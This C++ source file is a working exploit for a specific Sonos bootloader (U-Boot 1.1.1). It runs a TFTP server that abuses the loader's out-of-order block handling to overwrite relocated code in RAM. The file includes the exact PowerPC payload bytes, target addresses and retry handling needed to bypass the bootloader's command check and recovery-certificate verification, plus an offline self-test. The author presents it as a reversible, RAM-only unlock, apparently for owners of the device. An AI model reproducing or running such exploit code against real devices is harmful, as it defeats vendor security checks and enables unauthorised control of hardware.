// RAM-only command unlock for the stock Sonos Wembley U-Boot 1.1.1(1-16-3-0.9).
//
// _recoverme asks for <mac>.cert. Its TFTP client accepts out-of-order blocks
// and writes them at load_addr + (block - 1) * 512. Blocks 57164 and 57208
// replace the command-level check and the recovery certificate branch in the
// relocated image. Nothing is written to NOR or NAND; reset restores both.
// This is specific to the exact stock build named above.
//
// Build: c++ -std=c++17 -O2 -Wall -Wextra -pedantic uboot-ram-unlock.cpp -o uboot-ram-unlock
// Offline test: ./uboot-ram-unlock --self-test

#include <arpa/inet.h>
#include <netinet/in.h>
#include <poll.h>
#include <sys/socket.h>
#include <unistd.h>

#include <algorithm>
#include <array>
#include <atomic>
#include <cerrno>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <thread>
#include <vector>

namespace {

constexpr std::uint16_t kExploitBlock = 57164;
constexpr std::uint16_t kCertBlock = 57208;
constexpr std::uint32_t kLoadAddress = 0x00400000;
constexpr std::uint32_t kBranchAddress = 0x01fe9718;
constexpr std::uint32_t kCertBranchAddress = 0x01feee4c;
constexpr std::uint32_t kRamEnd = 0x02000000;

// Stock NOR offsets 0x5600..0x57ff. At offset 0x118 (instruction 0x5718),
// 409c0014 (bge 0x572c) becomes 48000014 (b 0x572c). The rest is the
// position-independent code already present in the relocated image.
constexpr std::array<std::uint8_t, 512> kDispatcherPayload = {
    0x54, 0x00, 0x0f, 0xfe, 0x7d, 0x26, 0x00, 0x39, 0x41, 0x82, 0x00, 0x0c,
    0x39, 0x40, 0x00, 0x00, 0x48, 0x00, 0x00, 0x10, 0x9b, 0xfc, 0x00, 0x00,
    0x3b, 0x7b, 0xff, 0xff, 0x3b, 0x9c, 0x00, 0x01, 0x30, 0xf9, 0xff, 0xff,
    0x7c, 0x07, 0xc9, 0x10, 0x31, 0x1b, 0xff, 0xff, 0x7d, 0x28, 0xd9, 0x10,
    0x7c, 0x0b, 0x48, 0x39, 0x7f, 0xeb, 0xfb, 0x78, 0x40, 0x82, 0xfd, 0xf8,
    0x2f, 0x9b, 0x00, 0x00, 0x41, 0x9e, 0x00, 0x0c, 0x38, 0x00, 0x00, 0x00,
    0x98, 0x1c, 0x00, 0x00, 0x7e, 0x89, 0xa3, 0x78, 0x3b, 0x61, 0x02, 0x10,
    0x3b, 0x80, 0x00, 0x00, 0x39, 0x40, 0x00, 0x00, 0x88, 0x09, 0x00, 0x00,
    0x2f, 0x80, 0x00, 0x20, 0x41, 0x9e, 0x00, 0x0c, 0x2f, 0x80, 0x00, 0x09,
    0x40, 0xbe, 0x00, 0x18, 0x8c, 0x09, 0x00, 0x01, 0x2f, 0x80, 0x00, 0x20,
    0x2f, 0x00, 0x00, 0x09, 0x41, 0xbe, 0xff, 0xf4, 0x41, 0x9a, 0xff, 0xf0,
    0x88, 0x09, 0x00, 0x00, 0x57, 0x8b, 0x10, 0x3a, 0x2f, 0x80, 0x00, 0x00,
    0x41, 0xbe, 0xfd, 0x64, 0x7d, 0x2b, 0xd9, 0x2e, 0x3b, 0x9c, 0x00, 0x01,
    0x88, 0x09, 0x00, 0x00, 0x2f, 0x80, 0x00, 0x00, 0x41, 0x9e, 0x00, 0x30,
    0x2f, 0x80, 0x00, 0x20, 0x41, 0x9e, 0x00, 0x28, 0x2f, 0x80, 0x00, 0x09,
    0x41, 0x9e, 0x00, 0x20, 0x8c, 0x09, 0x00, 0x01, 0x2f, 0x80, 0x00, 0x00,
    0x2c, 0x80, 0x00, 0x09, 0x2f, 0x00, 0x00, 0x20, 0x41, 0x9e, 0x00, 0x0c,
    0x41, 0x9a, 0x00, 0x08, 0x40, 0x86, 0xff, 0xe8, 0x89, 0x69, 0x00, 0x00,
    0x2f, 0x8b, 0x00, 0x00, 0x41, 0xbe, 0xfd, 0x20, 0x2f, 0x9c, 0x00, 0x0f,
    0x99, 0x49, 0x00, 0x00, 0x39, 0x29, 0x00, 0x01, 0x40, 0x9d, 0xff, 0x70,
    0x80, 0x7e, 0x80, 0x14, 0x38, 0x80, 0x00, 0x10, 0x4c, 0xc6, 0x31, 0x82,
    0x48, 0x00, 0x16, 0x79, 0x80, 0x61, 0x02, 0x10, 0x48, 0x00, 0x11, 0x29,
    0x7c, 0x7f, 0x1b, 0x79, 0x41, 0x82, 0x00, 0x10, 0x80, 0x1f, 0x00, 0x14,
    0x7f, 0x80, 0x90, 0x00, 0x48, 0x00, 0x00, 0x14, 0x80, 0x7e, 0x80, 0x18,
    0x3a, 0xc0, 0xff, 0xff, 0x48, 0x00, 0x16, 0x51, 0x48, 0x00, 0x00, 0x58,
    0x80, 0x1f, 0x00, 0x04, 0x7f, 0x9c, 0x00, 0x00, 0x40, 0x9d, 0x00, 0x14,
    0x80, 0x7e, 0x80, 0x1c, 0x3a, 0xc0, 0xff, 0xff, 0x48, 0x00, 0x16, 0x35,
    0x48, 0x00, 0x00, 0x3c, 0x80, 0x1f, 0x00, 0x0c, 0x7f, 0x85, 0xe3, 0x78,
    0x7f, 0x66, 0xdb, 0x78, 0x7c, 0x09, 0x03, 0xa6, 0x7e, 0x64, 0x9b, 0x78,
    0x4e, 0x80, 0x04, 0x21, 0x2f, 0x83, 0x00, 0x00, 0x41, 0x9e, 0x00, 0x08,
    0x3a, 0xc0, 0xff, 0xff, 0x80, 0x1f, 0x00, 0x08, 0x7e, 0xb5, 0x00, 0x38,
    0x48, 0x00, 0x17, 0xb5, 0x2f, 0x83, 0x00, 0x00, 0x40, 0xbe, 0xfb, 0xc0,
    0x88, 0x18, 0x00, 0x00, 0x4b, 0xff, 0xfb, 0xd0, 0x2f, 0x96, 0x00, 0x00,
    0x7e, 0xc3, 0xb3, 0x78, 0x40, 0x9e, 0x00, 0x08, 0x7e, 0xa3, 0xab, 0x78,
    0x80, 0x01, 0x03, 0x9c, 0xba, 0x41, 0x03, 0x60, 0x38, 0x21, 0x03, 0x98,
    0x7c, 0x08, 0x03, 0xa6, 0x4e, 0x80, 0x00, 0x20, 0x00, 0x01, 0x17, 0x0b,
    0x94, 0x21, 0xff, 0xd8, 0x7c, 0x08, 0x02, 0xa6, 0x42, 0x9f, 0x00, 0x05,
    0xbf, 0x21, 0x00, 0x0c, 0x7f, 0xc8, 0x02, 0xa6, 0x90, 0x01, 0x00, 0x2c,
    0x3b, 0x20, 0x00, 0x01, 0x80, 0x1e, 0xff, 0xf0, 0x3b, 0x80, 0x00, 0x00,
    0x7f, 0xc0, 0xf2, 0x14, 0x80, 0x7e, 0x80, 0x20, 0x48, 0x00, 0x0d, 0x9d,
    0x2f, 0x83, 0x00, 0x00, 0x41, 0x9e, 0x00, 0x14, 0x38, 0x80, 0x00, 0x00,
    0x38, 0xa0, 0x00, 0x0a, 0x48, 0x00, 0x61, 0xa1, 0x7c, 0x7c, 0x1b, 0x78,
    0x80, 0x7e, 0x80, 0x24, 0x48, 0x00, 0x0d, 0x7d,
};

// Stock NOR offsets 0xae00..0xae4f. At offset 0x4c (instruction 0xae4c),
// 41befe58 (beq 0xaca4) becomes 4bfffe58 (b 0xaca4), bypassing only the
// certificate memcmp after its independently enforced 964-byte size check.
constexpr std::array<std::uint8_t, 80> kCertPayload = {
    0x4c, 0xc6, 0x31, 0x82, 0x4b, 0xff, 0xbf, 0x71, 0x48, 0x00, 0x00, 0x58,
    0x81, 0x3e, 0x81, 0x20, 0x80, 0xa1, 0x00, 0x14, 0x80, 0x89, 0x00, 0x00,
    0x7f, 0x84, 0x28, 0x00, 0x41, 0x9e, 0x00, 0x18, 0x80, 0x7e, 0x81, 0x24,
    0x4c, 0xc6, 0x31, 0x82, 0x4b, 0xff, 0xbf, 0x4d, 0x38, 0x60, 0x00, 0x04,
    0x48, 0x00, 0x00, 0x34, 0x7c, 0x85, 0x23, 0x78, 0x3c, 0x60, 0x00, 0x40,
    0x38, 0x81, 0x00, 0x18, 0x4b, 0xff, 0x78, 0x8d, 0x3a, 0xe0, 0x00, 0x00,
    0x2f, 0x83, 0x00, 0x00, 0x4b, 0xff, 0xfe, 0x58,
};

struct Endpoint {
    sockaddr_in addr{};
    socklen_t len = sizeof(addr);
};

std::uint16_t get16(const std::uint8_t *p) {
    return static_cast<std::uint16_t>((p[0] << 8) | p[1]);
}

void put16(std::uint8_t *p, std::uint16_t v) {
    p[0] = static_cast<std::uint8_t>(v >> 8);
    p[1] = static_cast<std::uint8_t>(v);
}

bool make_address(const char *ip, std::uint16_t port, sockaddr_in *out) {
    std::memset(out, 0, sizeof(*out));
    out->sin_family = AF_INET;
    out->sin_port = htons(port);
    return inet_pton(AF_INET, ip, &out->sin_addr) == 1;
}

int open_bound_socket(const char *ip, std::uint16_t port) {
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) {
        std::perror("socket");
        return -1;
    }
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    sockaddr_in addr{};
    if (!make_address(ip, port, &addr) || bind(fd, reinterpret_cast<sockaddr *>(&addr), sizeof(addr)) < 0) {
        std::fprintf(stderr, "cannot bind UDP %s:%u: %s\n", ip, port, std::strerror(errno));
        close(fd);
        return -1;
    }
    return fd;
}

bool send_packet(int fd, const Endpoint &peer, const std::vector<std::uint8_t> &packet) {
    ssize_t n = sendto(fd, packet.data(), packet.size(), 0,
                       reinterpret_cast<const sockaddr *>(&peer.addr), peer.len);
    return n == static_cast<ssize_t>(packet.size());
}

std::vector<std::uint8_t> data_packet(std::uint16_t block, const std::uint8_t *data, std::size_t len) {
    std::vector<std::uint8_t> packet(4 + len);
    put16(packet.data(), 3);
    put16(packet.data() + 2, block);
    std::memcpy(packet.data() + 4, data, len);
    return packet;
}

std::vector<std::uint8_t> ack_packet(std::uint16_t block) {
    std::vector<std::uint8_t> packet(4);
    put16(packet.data(), 4);
    put16(packet.data() + 2, block);
    return packet;
}

bool receive_packet(int fd, Endpoint *peer, std::vector<std::uint8_t> *packet) {
    std::array<std::uint8_t, 2048> buffer{};
    peer->len = sizeof(peer->addr);
    ssize_t n = recvfrom(fd, buffer.data(), buffer.size(), 0,
                         reinterpret_cast<sockaddr *>(&peer->addr), &peer->len);
    if (n < 0)
        return false;
    packet->assign(buffer.begin(), buffer.begin() + n);
    return true;
}

struct ServerOptions {
    int retry_ms = 1000;
    int max_retries = 20;
    int overall_timeout_ms = 120000;
    int final_grace_ms = 1500;
    bool quiet = false;
};

using Clock = std::chrono::steady_clock;
using Milliseconds = std::chrono::milliseconds;

int remaining_ms(Clock::time_point deadline) {
    auto left = std::chrono::duration_cast<Milliseconds>(deadline - Clock::now()).count();
    return left > 0 ? static_cast<int>(std::min<long long>(left, 1000000)) : 0;
}

int serve_unlock(const char *ip, std::uint16_t port, const ServerOptions &options = {},
                 std::atomic<std::uint16_t> *bound_port = nullptr) {
    int request = open_bound_socket(ip, port);
    if (request < 0)
        return 1;
    int transfer = -1;
    auto finish = [&](int rc) {
        if (transfer >= 0)
            close(transfer);
        close(request);
        return rc;
    };

    if (bound_port) {
        sockaddr_in actual{};
        socklen_t len = sizeof(actual);
        if (getsockname(request, reinterpret_cast<sockaddr *>(&actual), &len) < 0)
            return finish(1);
        bound_port->store(ntohs(actual.sin_port));
    }

    const auto deadline = Clock::now() + Milliseconds(options.overall_timeout_ms);
    Endpoint client{};
    std::vector<std::uint8_t> packet;
    if (!options.quiet) {
        std::printf("waiting for _recoverme's TFTP request on %s:%u (RAM only, no flash writes)\n",
                    ip, static_cast<unsigned>(bound_port ? bound_port->load() : port));
        std::fflush(stdout);
    }

    // The initial wait is bounded too, which makes a failed self-test unable to
    // leave its server thread blocked forever.
    while (true) {
        int left = remaining_ms(deadline);
        if (left == 0) {
            std::fprintf(stderr, "timed out waiting for a TFTP request\n");
            return finish(1);
        }
        pollfd pfd{request, POLLIN, 0};
        int rc = poll(&pfd, 1, std::min(left, 200));
        if (rc < 0 && errno != EINTR) {
            std::perror("poll");
            return finish(1);
        }
        if (rc > 0 && (pfd.revents & POLLIN) && receive_packet(request, &client, &packet)) {
            if (packet.size() >= 4 && get16(packet.data()) == 1)
                break;
        }
    }

    transfer = open_bound_socket(ip, 0);
    if (transfer < 0)
        return finish(1);

    const std::array<std::uint8_t, 512> first{};
    int stage = 1;
    int retries = 0;
    bool final_sent = false;
    auto last_send = Clock::now() - Milliseconds(options.retry_ms);
    auto final_sent_at = Clock::time_point{};
    if (!options.quiet) {
        std::printf("request received; sending blocks 1, %u and %u\n",
                    static_cast<unsigned>(kExploitBlock), static_cast<unsigned>(kCertBlock));
        std::fflush(stdout);
    }

    auto succeed = [&](bool acknowledged) {
        if (!options.quiet) {
            std::printf("unlock %s: console commands and the recovery cert bypass were sent.\n"
                        "_recoverme should report bad cert size; that is expected and no flash\n"
                        "write followed. Both patches last until reset.\n",
                        acknowledged ? "acknowledged" : "sent, final ACK not received (unconfirmed)");
            if (!acknowledged)
                std::printf("Continue only if _recoverme reports bad cert size or printenv works.\n");
        }
        return finish(0);
    };

    while (remaining_ms(deadline) > 0) {
        const auto now = Clock::now();
        if (stage == 3 && final_sent) {
            // U-Boot sends the last ACK just before leaving its network loop.
            // If that ACK is lost, retransmitting DATA cannot elicit another.
            // Treat the final ACK as confirmation, not as a requirement.
            if (now - final_sent_at >= Milliseconds(options.final_grace_ms))
                return succeed(false);
        } else if (now - last_send >= Milliseconds(options.retry_ms)) {
            if (retries >= options.max_retries) {
                std::fprintf(stderr, "TFTP exchange did not complete at stage %d\n", stage);
                return finish(1);
            }
            const auto &data = stage == 1
                ? data_packet(1, first.data(), first.size())
                : stage == 2
                    ? data_packet(kExploitBlock, kDispatcherPayload.data(), kDispatcherPayload.size())
                    : data_packet(kCertBlock, kCertPayload.data(), kCertPayload.size());
            if (!send_packet(transfer, client, data)) {
                std::perror("sendto");
                return finish(1);
            }
            if (stage == 3) {
                final_sent = true;
                final_sent_at = now;
            }
            last_send = now;
            ++retries;
        }

        pollfd fds[2] = {{request, POLLIN, 0}, {transfer, POLLIN, 0}};
        int rc = poll(fds, 2, std::min(remaining_ms(deadline), 50));
        if (rc < 0 && errno != EINTR) {
            std::perror("poll");
            return finish(1);
        }
        if (rc <= 0)
            continue;

        // A repeated RRQ restarts the exchange, including when the first DATA
        // packet was lost and the loader never moved to our transfer port.
        if ((fds[0].revents & POLLIN) && receive_packet(request, &client, &packet)) {
            if (packet.size() >= 4 && get16(packet.data()) == 1) {
                stage = 1;
                retries = 0;
                final_sent = false;
                last_send = Clock::now() - Milliseconds(options.retry_ms);
            }
        }
        if ((fds[1].revents & POLLIN) && receive_packet(transfer, &client, &packet)) {
            if (packet.size() == 4 && get16(packet.data()) == 4) {
                std::uint16_t ack = get16(packet.data() + 2);
                if (stage == 1 && ack == 1) {
                    stage = 2;
                    retries = 0;
                    last_send = Clock::now() - Milliseconds(options.retry_ms);
                } else if (stage == 2 && ack == kExploitBlock) {
                    stage = 3;
                    retries = 0;
                    last_send = Clock::now() - Milliseconds(options.retry_ms);
                } else if (stage == 3 && final_sent && ack == kCertBlock) {
                    return succeed(true);
                }
            }
        }
    }

    std::fprintf(stderr, "TFTP exchange timed out\n");
    return finish(1);
}

struct TestScenario {
    const char *name;
    bool duplicate_rrq = false;
    int lose_data_stage = 0;
    int lose_ack_stage = 0;
    bool no_final_ack = false;
};

int self_test_client(std::uint16_t port, const TestScenario &scenario) {
    int fd = open_bound_socket("127.0.0.1", 0);
    if (fd < 0)
        return 1;
    auto finish = [&](int rc) { close(fd); return rc; };
    Endpoint server{};
    if (!make_address("127.0.0.1", port, &server.addr))
        return finish(1);

    const char request[] = "\0\1test.cert\0octet\0";
    const std::vector<std::uint8_t> rrq(request, request + sizeof(request) - 1);
    if (!send_packet(fd, server, rrq))
        return finish(1);

    Endpoint peer{};
    std::vector<std::uint8_t> packet;
    for (int stage = 1; stage <= 3; ++stage) {
        const bool duplicate = scenario.duplicate_rrq && stage == 1;
        const bool retransmit = duplicate || scenario.lose_data_stage == stage ||
                                scenario.lose_ack_stage == stage;
        const int copies = retransmit ? 2 : 1;
        for (int copy = 0; copy < copies; ++copy) {
            pollfd pfd{fd, POLLIN, 0};
            if (poll(&pfd, 1, 2000) <= 0 || !receive_packet(fd, &peer, &packet)) {
                std::fprintf(stderr, "%s: no DATA stage %d copy %d\n", scenario.name, stage, copy);
                return finish(1);
            }
            const std::uint16_t want_block = stage == 1 ? 1 : stage == 2 ? kExploitBlock : kCertBlock;
            const std::size_t want_size = stage == 1 ? 516 : stage == 2 ? 4 + kDispatcherPayload.size()
                                                                       : 4 + kCertPayload.size();
            const bool bad_payload = packet.size() == want_size && (stage == 2
                ? std::memcmp(packet.data() + 4, kDispatcherPayload.data(), kDispatcherPayload.size()) != 0
                : stage == 3 && std::memcmp(packet.data() + 4, kCertPayload.data(), kCertPayload.size()) != 0);
            if (packet.size() != want_size || get16(packet.data()) != 3 ||
                get16(packet.data() + 2) != want_block || bad_payload) {
                std::fprintf(stderr, "%s: bad DATA stage %d copy %d\n", scenario.name, stage, copy);
                return finish(1);
            }
            if (copy == 0 && duplicate) {
                if (!send_packet(fd, server, rrq))
                    return finish(1);
            }
            // With lost DATA, no ACK goes out and the server must retransmit.
            // With lost ACK, the client receives the retry before ACKing. The
            // real loader also retransmits its ACK on its own timeout.
        }
        if (stage == 3 && scenario.no_final_ack)
            return finish(0);
        const std::uint16_t block = stage == 1 ? 1 : stage == 2 ? kExploitBlock : kCertBlock;
        if (!send_packet(fd, peer, ack_packet(block)))
            return finish(1);
    }
    return finish(0);
}

int run_scenario(const TestScenario &scenario) {
    std::atomic<std::uint16_t> port{0};
    std::atomic<bool> done{false};
    int server_result = 1;
    ServerOptions options;
    options.retry_ms = 40;
    options.max_retries = 5;
    options.overall_timeout_ms = 2000;
    options.final_grace_ms = 80;
    options.quiet = true;
    std::thread server([&] {
        server_result = serve_unlock("127.0.0.1", 0, options, &port);
        done.store(true);
    });

    for (int i = 0; i < 200 && port.load() == 0 && !done.load(); ++i)
        std::this_thread::sleep_for(Milliseconds(5));
    int client_result = port.load() == 0 ? 1 : self_test_client(port.load(), scenario);
    server.join();   // Bounded by options.overall_timeout_ms even after a client failure.
    if (client_result || server_result) {
        std::fprintf(stderr, "%s: FAILED (server=%d client=%d)\n",
                     scenario.name, server_result, client_result);
        return 1;
    }
    std::printf("  PASS %s\n", scenario.name);
    return 0;
}

template <std::size_t N>
std::uint64_t payload_fingerprint(const std::array<std::uint8_t, N> &payload) {
    // FNV-1a 64, used as a regression fingerprint for every payload byte.
    std::uint64_t hash = 0xcbf29ce484222325ULL;
    for (std::uint8_t byte : payload) {
        hash ^= byte;
        hash *= 0x100000001b3ULL;
    }
    return hash;
}

int self_test() {
    constexpr std::uint32_t block_start = kLoadAddress + (kExploitBlock - 1u) * 512u;
    constexpr std::uint32_t cert_start = kLoadAddress + (kCertBlock - 1u) * 512u;
    static_assert(kDispatcherPayload.size() == 512, "unexpected dispatcher payload size");
    static_assert(kCertPayload.size() == 80, "unexpected cert payload size");
    static_assert(kBranchAddress - block_start == 0x118, "wrong branch offset");
    static_assert(kCertBranchAddress - cert_start == 0x4c, "wrong cert branch offset");
    static_assert(kDispatcherPayload[0x118] == 0x48 && kDispatcherPayload[0x119] == 0x00 &&
                  kDispatcherPayload[0x11a] == 0x00 && kDispatcherPayload[0x11b] == 0x14,
                  "dispatcher branch is not patched");
    static_assert(kCertPayload[0x4c] == 0x4b && kCertPayload[0x4d] == 0xff &&
                  kCertPayload[0x4e] == 0xfe && kCertPayload[0x4f] == 0x58,
                  "cert branch is not patched");
    static_assert(block_start + kDispatcherPayload.size() < kRamEnd, "dispatcher write exceeds RAM");
    static_assert(cert_start + kCertPayload.size() < kRamEnd, "cert write exceeds RAM");
    static_assert(kBranchAddress == 0x01fe4000 + 0x5718, "wrong relocated address");
    static_assert(kCertBranchAddress == 0x01fe4000 + 0xae4c, "wrong relocated cert address");
    static_assert(kLoadAddress + (kCertBlock - 1u) * 512u + kCertPayload.size() == 0x01feee50,
                  "wrong final write address");

    // Independently recorded after comparing every byte with the stock dump.
    if (payload_fingerprint(kDispatcherPayload) != 0x430d0db77d51af74ULL ||
        payload_fingerprint(kCertPayload) != 0xf6d99732e961383eULL) {
        std::fprintf(stderr, "full-payload fingerprint mismatch\n");
        return 1;
    }

    const TestScenario scenarios[] = {
        {"normal exchange"},
        {"duplicate RRQ restarts block 1", true},
        {"lost DATA is retransmitted", false, 2},
        {"lost intermediate ACK is recovered", false, 0, 2},
        {"missing final ACK is unconfirmed success", false, 0, 0, true},
    };
    for (const auto &scenario : scenarios)
        if (run_scenario(scenario) != 0)
            return 1;
    std::printf("self-test passed: full payload fingerprints, bounded ephemeral-port servers,\n"
                "three DATA writes, duplicate RRQ, DATA/ACK loss and final-ACK-loss handling\n");
    return 0;
}

void usage(const char *name) {
    std::printf("usage: %s [--bind IPv4] [--port N] | --self-test\n"
                "defaults: --bind 169.254.2.2 --port 69\n"
                "At the stock U-Boot prompt run _recoverme. This changes RAM only.\n", name);
}

} // namespace

int main(int argc, char **argv) {
    const char *ip = "169.254.2.2";
    std::uint16_t port = 69;
    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg == "--self-test") {
            return self_test();
        } else if (arg == "--bind" && i + 1 < argc) {
            ip = argv[++i];
        } else if (arg == "--port" && i + 1 < argc) {
            char *end = nullptr;
            unsigned long value = std::strtoul(argv[++i], &end, 10);
            if (!end || *end || value == 0 || value > 65535) {
                std::fprintf(stderr, "invalid port\n");
                return 2;
            }
            port = static_cast<std::uint16_t>(value);
        } else if (arg == "--help" || arg == "-h") {
            usage(argv[0]);
            return 0;
        } else {
            usage(argv[0]);
            return 2;
        }
    }
    sockaddr_in check{};
    if (!make_address(ip, port, &check)) {
        std::fprintf(stderr, "invalid IPv4 bind address: %s\n", ip);
        return 2;
    }
    return serve_unlock(ip, port);
}
